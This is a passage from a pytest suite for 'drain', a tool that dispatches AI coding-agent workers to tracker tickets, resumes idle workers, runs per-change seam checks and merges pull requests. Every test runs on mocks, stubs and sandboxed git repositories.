        d.wait_for_worker(ctx, "implement-1", "repo-1", [1])
    assert set(asked) == {"/x/repo/.claude/worktrees/implement-1"}


def test_a_blocked_worker_is_not_held_by_a_live_job(d, ctx, monkeypatch):
    monkeypatch.setattr(d, "IDLE_GRACE_SECONDS", 0.2)
    monkeypatch.setattr(d, "agent_status", lambda name: "blocked")
    monkeypatch.setattr(d, "live_job", lambda ws: "j")
    monkeypatch.setattr(d, "open_pr", lambda ctx, branch: None)
    with pytest.raises(d.DrainError) as caught:
        d.wait_for_worker(ctx, "implement-1", "repo-1", [1])
    assert "is blocked with no PR" in str(caught.value)


def test_an_idle_worker_with_a_live_job_is_not_done_until_the_job_ends(
    d, ctx, monkeypatch
):
    # Idle from tick 0, grace 3: with the job alive until tick 6 the grace starts at tick 6, and
    # the PR appears at tick 8. Without the job check the wait fails at tick 3.
    clock = SteppedClock()
    monkeypatch.setattr(d, "time", clock)
    monkeypatch.setattr(d, "IDLE_GRACE_SECONDS", 3)
    monkeypatch.setattr(d, "agent_status", lambda name: "idle")
    monkeypatch.setattr(d, "live_job", lambda ws: "sweep-1" if clock.tick < 6 else None)
    monkeypatch.setattr(
        d, "open_pr", lambda ctx, branch: {"number": 1} if clock.tick >= 8 else None
    )
    assert d.wait_for_worker(ctx, "implement-1", "repo-1", [1]) == "pr"


def test_a_live_job_does_not_outlast_the_wall_clock(d, ctx, monkeypatch):
    monkeypatch.setattr(d, "WALL_CLOCK_SECONDS", 0.3)
    monkeypatch.setattr(d, "agent_status", lambda name: "idle")
    monkeypatch.setattr(d, "live_job", lambda ws: "sweep-1")
    monkeypatch.setattr(d, "open_pr", lambda ctx, branch: None)
    with pytest.raises(d.DrainError) as caught:
        d.wait_for_worker(ctx, "implement-1", "repo-1", [1])
    assert "passed the 0.3s wall clock" in str(caught.value)


def test_the_same_idle_wait_with_no_slice_working_fails_at_the_grace(
    d, ctx, monkeypatch
):
    monkeypatch.setattr(d, "IDLE_GRACE_SECONDS", 0.2)
    monkeypatch.setattr(d, "agent_status", lambda name: "idle")
    monkeypatch.setattr(d, "slices_working", lambda ctx, spec: False)
    monkeypatch.setattr(d, "open_pr", lambda ctx, branch: None)
    monkeypatch.setattr(
        d, "run_group", lambda *a, **k: (0, "")
    )  # the one resume prompt
    monkeypatch.setattr(d, "say", lambda text: None)
    with pytest.raises(d.DrainError) as caught:
        d.wait_for_worker(ctx, "spec-1", "repo-spec-1", [1], spec=1)
    assert "is idle with no PR" in str(caught.value)


def test_a_spec_run_gets_the_spec_wall_clock_not_the_tickets(d, ctx, monkeypatch):
    monkeypatch.setattr(d, "WALL_CLOCK_SECONDS", 0.1)
    monkeypatch.setattr(d, "SPEC_WALL_CLOCK_SECONDS", 0.4)
    monkeypatch.setattr(d, "agent_status", lambda name: "working")
    started = time.monotonic()
    with pytest.raises(d.DrainError) as caught:
        d.wait_for_worker(ctx, "spec-1", "repo-spec-1", [1], spec=1)
    assert "passed the 0.4s wall clock" in str(caught.value)
    assert time.monotonic() - started >= 0.4


class ResumeRig:
    """A spec run idle with no PR on a stepped clock, `herdr agent prompt` recorded, not run."""

    def __init__(self, d, ctx, monkeypatch, grace=3, pr_at=None):
        self.clock, self.prompts, self.said = SteppedClock(), [], []
        monkeypatch.setattr(d, "time", self.clock)
        monkeypatch.setattr(d, "IDLE_GRACE_SECONDS", grace)
        monkeypatch.setattr(d, "SPEC_WALL_CLOCK_SECONDS", 100)
        monkeypatch.setattr(d, "WALL_CLOCK_SECONDS", 100)
        monkeypatch.setattr(d, "agent_status", lambda name: "idle")
        monkeypatch.setattr(d, "slices_working", lambda ctx, spec: False)
        monkeypatch.setattr(d, "live_job", lambda ws: None)
        monkeypatch.setattr(d, "live_shell", lambda ws, own_cwd=False: False)
        monkeypatch.setattr(d, "say", self.said.append)
        monkeypatch.setattr(
            d,
            "run_group",
            lambda cmd, cwd, timeout, preexec=None: (self.prompts.append(cmd), (0, ""))[
                1
            ],
        )
        monkeypatch.setattr(
            d,
            "open_pr",
            lambda ctx, branch: (
                {"number": 1}
                if pr_at is not None and self.clock.tick >= pr_at
                else None
            ),
        )


def test_an_idle_spec_run_with_no_pr_gets_one_resume_prompt_and_a_progress_line(
    d, ctx, monkeypatch
):
    rig = ResumeRig(d, ctx, monkeypatch, pr_at=5)
    assert d.wait_for_worker(ctx, "spec-1", "repo-spec-1", [1], spec=1) == "pr"
    assert len(rig.prompts) == 1
    assert rig.prompts[0][:4] == ["herdr", "agent", "prompt", "repo-spec-1"]
    assert "idle with no integration PR" in rig.prompts[0][4]
    assert [t for t in rig.said if t.startswith("resumed: repo-spec-1")], rig.said


def test_a_spec_run_idle_again_after_the_resume_is_handed_over_naming_the_resume(
    d, ctx, monkeypatch
):
    rig = ResumeRig(d, ctx, monkeypatch)
    with pytest.raises(d.DrainError) as caught:
        d.wait_for_worker(ctx, "spec-1", "repo-spec-1", [1], spec=1)
    assert len(rig.prompts) == 1, "exactly one resume, however long it stays idle"
    assert "drain's one resume prompt did not help" in str(caught.value)
    assert rig.clock.tick >= 6, (
        "the grace restarted after the resume: two full graces, not one"
    )


def test_a_plain_worker_idle_with_no_pr_is_prompted_and_not_handed_off_yet_2151(
    d, ctx, monkeypatch
):
    rig = ResumeRig(d, ctx, monkeypatch, pr_at=5)
    assert d.wait_for_worker(ctx, "implement-1", "repo-1", [1]) == "pr"
    assert len(rig.prompts) == 1
    assert rig.prompts[0][:4] == ["herdr", "agent", "prompt", "repo-1"]
    assert "Finish /implement" in rig.prompts[0][4]
    assert "integration PR" not in rig.prompts[0][4]
    assert [t for t in rig.said if t.startswith("resumed: repo-1 ")], rig.said


def test_a_plain_worker_idle_again_after_the_resume_is_a_failed_build_2151(
    d, ctx, monkeypatch
):
    rig = ResumeRig(d, ctx, monkeypatch)
    with pytest.raises(d.IdleAfterResume) as caught:
        d.wait_for_worker(ctx, "implement-1", "repo-1", [1])
    assert len(rig.prompts) == 1
    assert "drain's one resume prompt did not help" in str(caught.value)
    assert rig.clock.tick >= 6, "two full graces, not one"


def test_a_plain_worker_idle_beside_a_live_job_is_not_resumed_2151(d, ctx, monkeypatch):
    rig = ResumeRig(d, ctx, monkeypatch, pr_at=8)
    monkeypatch.setattr(
        d, "live_job", lambda ws: "sweep-1" if rig.clock.tick < 6 else None
    )
    assert d.wait_for_worker(ctx, "implement-1", "repo-1", [1]) == "pr"
    assert rig.prompts == []


def spec_with_slices(d, ctx, monkeypatch, statuses, with_pr=()):
    """A `ResumeRig` whose spec #1 holds the slices of `statuses`, each in the named status."""
    rig = ResumeRig(d, ctx, monkeypatch)
    names = {d.agent_name(ctx, n, d.TICKET): s for n, s in statuses.items()}
    monkeypatch.setattr(d, "claimed_slices", lambda ctx, spec: list(statuses))
    monkeypatch.setattr(d, "agent_status", lambda name: names.get(name, "idle"))
    monkeypatch.setattr(
        d,
        "open_pr",
        lambda ctx, branch: (
            {"number": 9}
            if branch in {d.branch_of(n, d.TICKET) for n in with_pr}
            else None
        ),
    )
    monkeypatch.setattr(
        d,
        "issue_view",
        lambda ctx, n, fields: {"state": "OPEN"},
    )
    return rig


def test_a_stale_spec_run_also_prompts_each_idle_slice_worker_with_no_pr_once_2350(
    d, ctx, monkeypatch
):
    statuses = {2: "idle", 3: "idle", 4: "blocked"}
    rig = spec_with_slices(d, ctx, monkeypatch, statuses, with_pr=(3,))
    with pytest.raises(d.IdleAfterResume):
        d.wait_for_worker(ctx, "spec-1", "repo-spec-1", [1], spec=1)
    assert [cmd[3] for cmd in rig.prompts] == [
        d.agent_name(ctx, 2, d.TICKET),
        "repo-spec-1",
    ]
    assert "background command" in rig.prompts[0][4]
    assert [t for t in rig.said if t.startswith("resumed: " + rig.prompts[0][3])]


def test_a_slice_prompt_that_fails_is_said_and_the_spec_is_still_resumed_2350(
    d, ctx, monkeypatch
):
    rig = spec_with_slices(d, ctx, monkeypatch, {2: "idle"})
    slice_agent = d.agent_name(ctx, 2, d.TICKET)

    def run(cmd, cwd, timeout, preexec=None):
        rig.prompts.append(cmd)
        return (1, "no such pane") if cmd[3] == slice_agent else (0, "")

    monkeypatch.setattr(d, "run_group", run)
    with pytest.raises(d.IdleAfterResume):
        d.wait_for_worker(ctx, "spec-1", "repo-spec-1", [1], spec=1)
    assert [cmd[3] for cmd in rig.prompts] == [slice_agent, "repo-spec-1"]
    assert [t for t in rig.said if "no such pane" in t], rig.said


def test_a_slice_already_merged_into_the_spec_branch_is_not_prompted_2350(
    d, ctx, monkeypatch
):
    import tracker

    rig = spec_with_slices(d, ctx, monkeypatch, {2: "idle", 3: "idle"})
    ctx.tracker = tracker.MemoryTracker(merged={"spec-1": ["Closes #2"]})
    with pytest.raises(d.IdleAfterResume):
        d.wait_for_worker(ctx, "spec-1", "repo-spec-1", [1], spec=1)
    assert [cmd[3] for cmd in rig.prompts] == [
        d.agent_name(ctx, 3, d.TICKET),
        "repo-spec-1",
    ]


def test_a_herdr_that_stops_answering_for_a_slice_still_resumes_the_spec_2350(
    d, ctx, monkeypatch
):
    rig = spec_with_slices(d, ctx, monkeypatch, {2: "idle"})
    slice_agent = d.agent_name(ctx, 2, d.TICKET)

    def status(name):
        if name == slice_agent:
            raise d.DrainStop("herdr did not answer")
        return "idle"

    monkeypatch.setattr(d, "agent_status", status)
    with pytest.raises(d.IdleAfterResume):
        d.wait_for_worker(ctx, "spec-1", "repo-spec-1", [1], spec=1)
    assert [cmd[3] for cmd in rig.prompts] == ["repo-spec-1"]
    assert [t for t in rig.said if "herdr did not answer" in t], rig.said


def test_a_blocked_spec_run_is_not_resumed(d, ctx, monkeypatch):
    rig = ResumeRig(d, ctx, monkeypatch)
    monkeypatch.setattr(d, "agent_status", lambda name: "blocked")
    with pytest.raises(d.DrainError) as caught:
        d.wait_for_worker(ctx, "spec-1", "repo-spec-1", [1], spec=1)
    assert rig.prompts == [] and "is blocked with no PR" in str(caught.value)


def test_the_wall_clock_still_bounds_a_resumed_spec_run(d, ctx, monkeypatch):
    rig = ResumeRig(d, ctx, monkeypatch, grace=50)
    monkeypatch.setattr(d, "SPEC_WALL_CLOCK_SECONDS", 60)
    with pytest.raises(d.DrainError) as caught:
        d.wait_for_worker(ctx, "spec-1", "repo-spec-1", [1], spec=1)
    assert len(rig.prompts) == 1 and "wall clock" in str(caught.value)


def test_work_hands_a_spec_over_after_the_resume_without_a_second_try(d, monkeypatch):
    calls = []

    def wait(ctx, branch, agent, tickets, spec=None, resumed=None):
        calls.append(spec)
        raise d.IdleAfterResume(
            "the worker repo-spec-1 is idle with no PR, and drain's one resume prompt did not help"
        )

    ctx = type(
        "Ctx", (), {"repo": "o/r", "root": "/x", "log_dir": "/l", "tracker": None}
    )()
    monkeypatch.setattr(d, "wait_for_worker", wait)
    monkeypatch.setattr(d, "dispatch", lambda ctx, bundle, kind: None)
    monkeypatch.setattr(d, "announce", lambda *a: None)
    monkeypatch.setattr(d, "nudge", lambda *a: calls.append("nudge"))
    monkeypatch.setattr(d, "agent_name", lambda ctx, lead, kind: "repo-spec-1")
    started = []
    results, reason = d.work(ctx, 1, [], False, started, d.SPEC)
    assert results is None and "resume prompt did not help" in reason
    assert calls == [1], "one wait, no nudge: the resume was the second try"


def test_a_failed_resume_prompt_is_the_one_resume_across_a_bundles_waits(
    d, ctx, monkeypatch
):
    rig = ResumeRig(d, ctx, monkeypatch)
    monkeypatch.setattr(
        d,
        "run_group",
        lambda cmd, cwd, timeout, preexec=None: (
            rig.prompts.append(cmd),
            (1, "no start"),
        )[1],
    )
    shared = set()
    for _ in range(2):  # work()'s two attempts: the second wait must not resume again
        with pytest.raises(d.DrainError):
            d.wait_for_worker(ctx, "spec-1", "repo-spec-1", [1], spec=1, resumed=shared)
    assert len(rig.prompts) == 1


def test_resume_of_a_gone_worker_is_a_worker_gone_not_a_prompt(d, ctx, monkeypatch):
    rig = ResumeRig(d, ctx, monkeypatch)
    monkeypatch.setattr(d, "agent_status", lambda name: None)
    with pytest.raises(d.WorkerGone):
        d.resume(ctx, "repo-spec-1", spec=1)
    assert rig.prompts == []


def _barren_ctx(issues, broken=None):
    import tracker

    return type(
        "Ctx",
        (),
        {"repo": "o/r", "tracker": tracker.MemoryTracker(issues, broken=broken)},
    )()


def test_a_barren_spec_names_each_blocked_slice_with_its_blockers_and_its_own_wording(
    d,
):
    issues = [
        mem_issue(1, ["spec"]),
        mem_issue(2, [], parent=1, blockers=[7]),
        mem_issue(3, [], parent=1),
    ]
    ctx = _barren_ctx(issues)
    by_number = {i["number"]: i for i in issues}
    buckets = {
        "slice": [],
        "blocked": [{"number": 2, "blockers": [], "why": "native dependencies"}],
        "unresolved": [{"number": 3, "blockers": [], "why": "no Blocked by"}],
    }
    why = d.barren_specs(ctx, by_number, buckets, {1})
    assert why == {
        1: "spec with no dispatchable slice: #2 blocked by #7; #3 blocker state unresolved: no Blocked by"
    }


def test_a_passed_over_blocked_entry_with_no_listed_blockers_names_its_native_blockers(
    d,
):
    issues = [mem_issue(1, [], blockers=[7]), mem_issue(7, [])]
    ctx = _barren_ctx(issues)
    buckets = {
        "blocked": [{"number": 1, "blockers": [], "why": "native dependencies"}],
        "unresolved": [],
    }
    why = dict(d.passed_over(ctx, {i["number"]: i for i in issues}, buckets))
    assert why[1] == "blocked by #7"


def test_a_barren_spec_whose_slice_parents_cannot_be_read_does_not_claim_it_has_no_slice(
    d,
):
    issues = [mem_issue(1, ["spec"]), mem_issue(2, [], parent=1)]
    ctx = _barren_ctx(issues, broken={"parent_link:2": "boom"})
    buckets = {
        "slice": [],
        "blocked": [{"number": 2, "blockers": [3], "why": ""}],
        "unresolved": [],
    }
    why = d.barren_specs(ctx, {i["number"]: i for i in issues}, buckets, {1})
    assert (
        "could not be read" in why[1]
        and "#2" in why[1]
        and "has no ready slice" not in why[1]
    )


def test_anchor_naming_a_barren_spec_is_refused_with_the_pass_over_reason(sb):
    sb.write_state(
        {
            1: SPEC,
            2: {"parent": 1, "body": "## Blocked by\n\n- #9\n"},
            9: {"labels": []},
        }
    )
    r = sb.drain("--anchor", "1", "--once")
    assert "--anchor #1 is passed over: spec with no dispatchable slice" in (
        r.stdout + r.stderr
    )
    assert sb.dispatch_runs() == []


def test_run_group_kills_what_a_command_started(d, tmp_path):
    pidfile = str(tmp_path / "pid")
    with pytest.raises(d.DrainError):
        d.run_group(
            ["sh", "-c", f"sleep 30 & echo $! > {pidfile}; sleep 30"], str(tmp_path), 1
        )
    pid = int(read(pidfile))
    for _ in range(30):
        try:
            os.kill(pid, 0)
        except ProcessLookupError:
            return
        time.sleep(0.1)
    pytest.fail("the command's grandchild survived the wall clock")


LISTED = "selector: listed 1 suite from `bash tests/all.sh --changed origin/main --list`\n\n```\nalpha/a.test.sh\n```"


def pr_comments(sb):
    return [b for _, b in sb.state().get("pr_comments", [])]


def test_a_green_seam_leaves_its_listing_on_the_pr_and_the_merge_lands(sb):
    sb.write_state({1: {}})
    gate_repo(sb, ["alpha/a.test.sh"])
    r = sb.drain(
        "--once"
    )  # main has not moved past the PR: a repo that declares a narrowed line still gets its run
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert pr_comments(sb) == [LISTED]


def test_a_red_seam_leaves_its_listing_judging_nothing_and_still_blocks_the_merge(sb):
    sb.write_state({1: {}})
    gate_repo(sb, ["alpha/a.test.sh"])
    sb.drain("--once", env={"SEAM_RED": "zeta/z.test.sh"})
    assert "merged" not in sb.state()
    assert pr_comments(sb) and set(pr_comments(sb)) == {LISTED}
    assert "seam" in sb.handed_comment(1)[0]


def test_a_listing_that_prints_nothing_is_not_checked_and_a_green_seam_still_merges(sb):
    sb.write_state({1: {}})
    gate_repo(sb, [])
    sb.drain("--once")
    assert [m[0] for m in sb.state()["merged"]] == [[1]]
    assert len(pr_comments(sb)) == 1
    assert pr_comments(sb)[0].startswith("selector: not checked: ")
    assert "printed nothing" in pr_comments(sb)[0]


def test_a_repo_with_no_narrowed_line_gets_no_selector_comment_green_or_red(sb):
    sb.write_state({1: {}})
    gate_repo(sb, ["alpha/a.test.sh"], declared=False)
    sb.drain("--once", env={"RESET_TO_OLD": "1"})
    assert [m[0] for m in sb.state()["merged"]] == [[1]]
    sb.write_state({1: {}})
    sb.drain("--once", env={"RESET_TO_OLD": "1", "SEAM_RED": "zeta/z.test.sh"})
    assert pr_comments(sb) == []


def test_a_comment_that_cannot_be_posted_does_not_stop_a_green_merge(sb):
    sb.write_state({1: {}})
    gate_repo(sb, ["alpha/a.test.sh"])
    r = sb.drain("--once", env={"PR_COMMENT_FAIL": "1"})
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert pr_comments(sb) == []


def test_a_seam_command_with_a_trailing_semicolon_and_a_comment_runs_as_declared(sb):
    sb.write_state({1: {}})
    sb.set_seam('echo ran >> "$SEAM_LOG"; # the repo\'s own seam')
    sb.drain("--once")
    assert [m[0] for m in sb.state()["merged"]] == [[1]]
    assert sb.seam_runs() == ["ran"]


def test_a_relative_log_dir_still_gives_the_seam_its_selector_listing(sb):
    # The seam runs in a scratch tree, so a selector path left relative to drain's cwd would miss.
    sb.write_state({1: {}})
    gate_repo(sb, ["alpha/a.test.sh"])
    r = subprocess.run(
        [sys.executable, DRAIN, "--repo", sb.repo, "--once"],
        capture_output=True,
        text=True,
        cwd=sb.tmp,
        env=sb.drain_env({"DRAIN_LOG_DIR": "rel-logs"}),
    )
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert pr_comments(sb) == [LISTED]


# --- The in-memory tracker -------------------------------------------------


def mem_issue(n, labels, body="", parent=None, **extra):
    return {
        "number": n,
        "title": f"t{n}",
        "state": "open",
        "body": body,
        "assignees": [],
        "comments": [],
        "labels": [{"name": x} for x in labels],
        **({"parent": parent} if parent else {}),
        **extra,
    }


def test_resumable_and_claimed_slices_each_read_the_claimed_queue_once(
    d, ctx, monkeypatch
):
    """`resumable` and `claimed_slices` share `claimed_issues`, one tracker read per call. They
    run at different moments of a pass (the pick, then every look at a spec run whose slices are
    claimed after dispatch), so each must read live: one read shared across them would be stale."""
    import tracker

    mem = tracker.MemoryTracker(
        [
            mem_issue(1, ["spec", "in-progress"]),
            mem_issue(2, ["in-progress"], parent=1),
            mem_issue(3, ["in-progress", "ready-for-human"], parent=1),
            mem_issue(4, ["in-progress"], pull_request={"url": "u"}),
        ]
    )
    reads = []
    monkeypatch.setattr(
        mem, "claimed", lambda real=mem.claimed: reads.append(1) or real()
    )
    ctx.tracker = mem
    assert d.claimed_slices(ctx, 1) == [2]
    assert len(reads) == 1
    d.resumable(ctx, set())
    assert len(reads) == 2
    assert [i["number"] for i in d.claimed_issues(ctx)] == [1, 2]


def test_read_queue_runs_on_the_in_memory_tracker_and_lists_it_once(d, ctx):
    import tracker

    mem = tracker.MemoryTracker(
        [
            mem_issue(5, ["ready-for-agent"], body="## Blocked by\n\nNone\n"),
            mem_issue(
                6,
                ["ready-for-agent", "ready-for-human"],
                body="## Blocked by\n\nNone\n",
            ),
            mem_issue(7, ["ready-for-agent", "in-progress"]),
        ]
    )
    listed = []
    real = mem.issues
    ctx.tracker = type(
        "Spy",
        (),
        {
            "__getattr__": lambda self, name: getattr(mem, name),
            "issues": lambda self, label: listed.append(label) or real(label),
        },
    )()
    queue, waiting, stranded, passed, _ = d.read_queue(ctx)
    assert queue == [(5, "t5", d.TICKET)] and waiting == [] and stranded == []
    assert dict(passed)[6] == "ready-for-human" and dict(passed)[7].startswith(
        "claimed"
    )
    assert listed == ["ready-for-agent"], (
        "the frontier classifies drain's own listing, not a second read"
    )
    assert "issues" not in vars(mem), "the tracker itself is never patched"


def test_a_tracker_that_cannot_answer_is_a_drain_error(d, ctx):
    import tracker

    ctx.tracker = tracker.MemoryTracker(broken={"claimed": "gh down"})
    with pytest.raises(d.DrainError, match="gh down"):
        d.claimed_issues(ctx)


def test_once_drains_a_ticket_through_the_in_memory_tracker_with_no_gh(
    sb, d, monkeypatch
):
    """#1785's named seam: `drain --once` (the loop `main` runs, given its `Ctx`) on the in-memory
    tracker. Git, herdr, merge-cleanup and the seam are the sandbox's real repo and stubs; every
    tracker question goes to `MemoryTracker`, and a `gh` that is run at all fails the test."""
    import tracker

    for key, value in sb.drain_env().items():
        monkeypatch.setenv(key, value)
    gh_log = str(Path(sb.tmp, "gh-called.log"))
    write(Path(sb.bin, "gh"), f'#!/bin/sh\necho "$@" >> {gh_log}\nexit 1\n', 0o755)
    monkeypatch.setattr(d, "IDLE_GRACE_SECONDS", 0.3)
    branch = "implement-1"
    view = {
        "number": 101,
        "url": "https://example.test/pull/101",
        "isDraft": False,
        "state": "OPEN",
        "mergeStateStatus": "CLEAN",
        "statusCheckRollup": [],
        "closingIssuesReferences": [{"number": 1}],
        "body": "Door: two-way: nothing",
    }
    mem = tracker.MemoryTracker(
        [mem_issue(1, ["ready-for-agent"], body="## Blocked by\n\nNone\n")],
        prs=[{"number": 101, "url": view["url"], "head": branch}],
        pr_views={branch: view, 101: view},
        repo="me/repo",
    )

    def dispatch(
        ctx, bundle, kind
    ):  # implement-dispatch and its worker: claim, build, push, PR
        assert (bundle, kind) == ([1], d.TICKET)
        mem.issue(1)["labels"] = [{"name": "in-progress"}]
        wt = d.workspace_path(ctx, 1, kind)
        sb.git(sb.repo, "worktree", "add", "-q", "-b", branch, wt, "origin/main")
        write(Path(wt, "work-1.txt"), "built\n")
        sb.git(wt, "add", ".")
        sb.git(wt, "commit", "-qm", "build 1")
        sb.git(wt, "push", "-q", "origin", f"HEAD:{branch}")
        head = sb.git(wt, "rev-parse", "HEAD")
        view.update(headRefOid=head, mergeCommit={"oid": "m" + head})

    monkeypatch.setattr(d, "dispatch", dispatch)

    ctx = d.Ctx(
        sb.repo,
        "me/repo",
        "origin/main",
        str(Path(sb.tmp, "logs")),
        d.BUNDLE_MAX,
        None,
        mem,
    )
    Path(ctx.log_dir).mkdir(parents=True)
    result = d.drain(ctx, 1, "--once")

    assert result.stop is None and result.ended == "--once reached", result
    assert [(m["tickets"], m["via"], m["sha"]) for m in result.merged] == [
        ([1], view["url"], "m" + view["headRefOid"])
    ]
    assert mem.merges == [(101, view["headRefOid"])]
    assert [body for n, body in mem.comments if n == 1] == [
        "drain anchor: implement-1" + STATUS_TAIL,
        "drain bundle: 1 (of 0 candidates)" + STATUS_TAIL,
    ]
    assert result.passed == []  # #1 left the ready listing when it was claimed
    assert Path(ctx.log_dir, f"{branch}-seam.log").exists(), (
        "the per-change command ran"
    )
    assert branch in read(sb.cleanup_log)
    assert not Path(gh_log).exists(), read(gh_log)


def test_noted_reads_back_comments_posted_to_the_in_memory_tracker(d, ctx):
    """`MemoryTracker.comment` lands on the issue, so `noted` round-trips without gh (#1879)."""
    import tracker

    ctx.tracker = tracker.MemoryTracker(
        [mem_issue(5, ["in-progress"]), mem_issue(6, [])]
    )
    ctx.tracker.comment(5, f"{d.ANCHOR_NOTE} implement-5")
    ctx.tracker.comment(5, f"{d.BUNDLE_NOTE} 5 6 (of 9 candidates)")
    assert d.noted(ctx, 5) == {6}


def test_resumable_finds_an_anchor_posted_to_the_in_memory_tracker(d, ctx):
    import tracker

    ctx.tracker = tracker.MemoryTracker([mem_issue(5, ["in-progress"])])
    assert d.resumable(ctx, set()) is None
    ctx.tracker.comment(5, f"{d.ANCHOR_NOTE} implement-5")
    assert d.resumable(ctx, set()) == (5, "ticket")


def test_relabel_and_closing_commit_run_on_the_in_memory_tracker(d, ctx):
    import tracker

    ctx.tracker = tracker.MemoryTracker(
        [
            mem_issue(
                5,
                ["in-progress"],
                assignees=[{"login": "me"}],
                events=[{"event": "closed", "commit_id": "abc"}],
            ),
            mem_issue(6, [], events=[]),
        ]
    )
    d.relabel(ctx, 5, "ready-for-agent")
    assert (
        tracker.labels(ctx.tracker.issue(5)) == {"ready-for-agent"}
        and ctx.tracker.issue(5)["assignees"] == []
    )
    assert d.closing_commit(ctx, 5) == "abc"
    with pytest.raises(d.DrainError, match="no closed event"):
        d.closing_commit(ctx, 6)


def test_a_handed_ticket_ends_ready_for_human_and_not_ready_for_agent(
    d, ctx, monkeypatch
):
    """`hand_to_chris` leaves one state label: `ready-for-human`, with `ready-for-agent` gone."""
    import tracker

    ctx.tracker = tracker.MemoryTracker(
        [
            mem_issue(
                5, ["in-progress", "ready-for-agent"], assignees=[{"login": "me"}]
            ),
            mem_issue(
                6, ["in-progress", "ready-for-agent"], assignees=[{"login": "me"}]
            ),
        ]
    )
    monkeypatch.setattr(d, "stop_worker", lambda name: None)
    monkeypatch.setattr(d, "bundle_of", lambda ctx, anchor, kind: [5, 6])
    assert d.hand_to_chris(ctx, 5, "boom.", d.TICKET) == [5, 6]
    for n in (5, 6):
        assert tracker.labels(ctx.tracker.issue(n)) == {"ready-for-human"}


def test_stop_worker_swallows_a_pane_close_that_fails(d, monkeypatch):
    """A pane already gone makes `herdr pane close` exit non-zero: `stop_worker` is best effort."""
    import shellcmd

    monkeypatch.setattr(d, "agent_info", lambda name: {"pane_id": "p9"})
    seen = []

    def close(args, **kw):
        seen.append(args)
        raise shellcmd.CmdError("herdr pane close p9: pane not found")

    monkeypatch.setattr(shellcmd, "herdr", close)
    d.stop_worker("w")
    assert seen == [["pane", "close", "p9"]]


# --- #1949: the merge rerun skips a head the worker's run already covered ---------------------

AT_HEAD = "Seam run at: {head}"
SKIPPED = "seam rerun skipped"


def mover(sb):
    """A second clone of origin on main, the way another merge moves main
    without drain's own checkout seeing it before its fetch."""
    path = str(Path(sb.tmp, "mover"))
    sb.git(sb.tmp, "clone", "-q", "-b", "main", sb.origin, path)
    return path


def move_main(path):
    for args in (
        ["commit", "-q", "--allow-empty", "-m", "moved"],
        ["push", "-q", "origin", "HEAD:main"],
    ):
        subprocess.run(["git", "-C", path, *args], check=True, capture_output=True)


def test_a_head_the_worker_ran_on_with_main_in_it_skips_the_rerun_and_says_so_on_the_pr(
    sb,
):
    sb.write_state({1: {}})
    sb.set_seam('echo run >> "$SEAM_LOG"')
    r = sb.drain("--once", env={"SEAM_AT": AT_HEAD})
    st = sb.state()
    assert [m[0] for m in st["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == []
    head, main = (
        st["prs"]["implement-1"]["head"],
        sb.git(sb.repo, "rev-parse", "origin/main"),
    )
    assert pr_comments(sb) == [
        f"{SKIPPED}: origin/main {main} is in the head {head}, worker's run at {head}"
    ]


@pytest.mark.parametrize(
    "env",
    [
        {"SEAM_AT": "Seam run at: " + "0" * 40},  # the worker's run was on another sha
        {"SEAM_AT": AT_HEAD + "\nSeam run at: " + "0" * 40},  # two lines that disagree
        {
            "SEAM_AT": AT_HEAD,
            "PR_AGENTS": '## End-to-end seam\n\n- **Seam**: `echo pr >> "$SEAM_LOG"`\n',
        },
        {},  # a body with no line
    ],
)
def test_anything_short_of_all_three_checks_reruns(sb, env):
    sb.write_state({1: {}})
    sb.set_seam('echo run >> "$SEAM_LOG"')
    r = sb.drain("--once", env=env)
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["run"]
    assert not [b for b in pr_comments(sb) if b.startswith(SKIPPED)]


def test_a_body_saying_the_seam_deferred_gets_no_skip_and_drains_own_run_defers_it(
    sb,
):
    # #2038: a worker whose run exited 75 writes this in place of `Seam run at:`
    sb.write_state({1: {}})
    defer_seam(sb, "streaming")
    r = sb.drain("--once", env={"SEAM_AT": "Seam deferred at: {head} | obs: streaming"})
    assert "merged" not in sb.state(), r.stdout
    assert deferred_notes(sb) == ["deferred: obs: streaming"]
    assert not [b for b in pr_comments(sb) if b.startswith(SKIPPED)]


def test_a_main_moved_since_drains_last_look_reruns_though_the_seam_section_is_the_same(
    sb,
):
    # Another clone moves main, touching no AGENTS.md: only the ancestor
    # check, read after drain's own fetch, sees it.
    other = mover(sb)
    sb.write_state({1: {}})
    sb.set_seam('echo run >> "$SEAM_LOG"')
    sb.git(other, "pull", "-q", "origin", "main")
    move_main(other)
    r = sb.drain("--once", env={"SEAM_AT": AT_HEAD})
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["run"]
    assert not [b for b in pr_comments(sb) if b.startswith(SKIPPED)]


def test_a_seam_section_that_declares_no_command_merges_nothing_even_with_the_line(sb):
    sb.write_state({1: {}})
    write(
        str(Path(sb.repo, "AGENTS.md")),
        "## End-to-end seam\n\n- **Blind to**: the live editor\n",
    )
    sb.git(sb.repo, "commit", "-qam", "no command")
    sb.git(sb.repo, "push", "-q", "origin", "main")
    sb.drain("--once", env={"SEAM_AT": AT_HEAD})
    assert "merged" not in sb.state()
    assert "declares no per-change command" in sb.handed_comment(1)[0]


def test_main_moving_after_a_skip_is_checked_again_before_the_merge(sb):
    other = mover(sb)
    sb.write_state({1: {}})
    sb.set_seam('echo run >> "$SEAM_LOG"')
    sb.git(other, "pull", "-q", "origin", "main")
    r = sb.drain("--once", env={"SEAM_AT": AT_HEAD, "MOVE_ON_COMMENT": other})
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == [
        "run"
    ]  # main moved off the head: the second check runs it


def test_main_moving_during_a_rerun_is_checked_again_before_the_merge(sb):
    other = mover(sb)
    sb.write_state({1: {}})
    flag = str(Path(sb.tmp, "moved-once"))
    sb.set_seam(
        f'echo run >> "$SEAM_LOG"; test -e {flag} || {{ touch {flag}; '
        f"git -C {other} commit -q --allow-empty -m moved && git -C {other} push -q origin HEAD:main; }}"
    )
    sb.git(other, "pull", "-q", "origin", "main")
    r = sb.drain("--once")
    assert [m[0] for m in sb.state()["merged"]] == [[1]], r.stdout
    assert sb.seam_runs() == ["run", "run"]


def test_a_skip_comment_that_cannot_be_posted_reruns_rather_than_merge_unrecorded(sb):
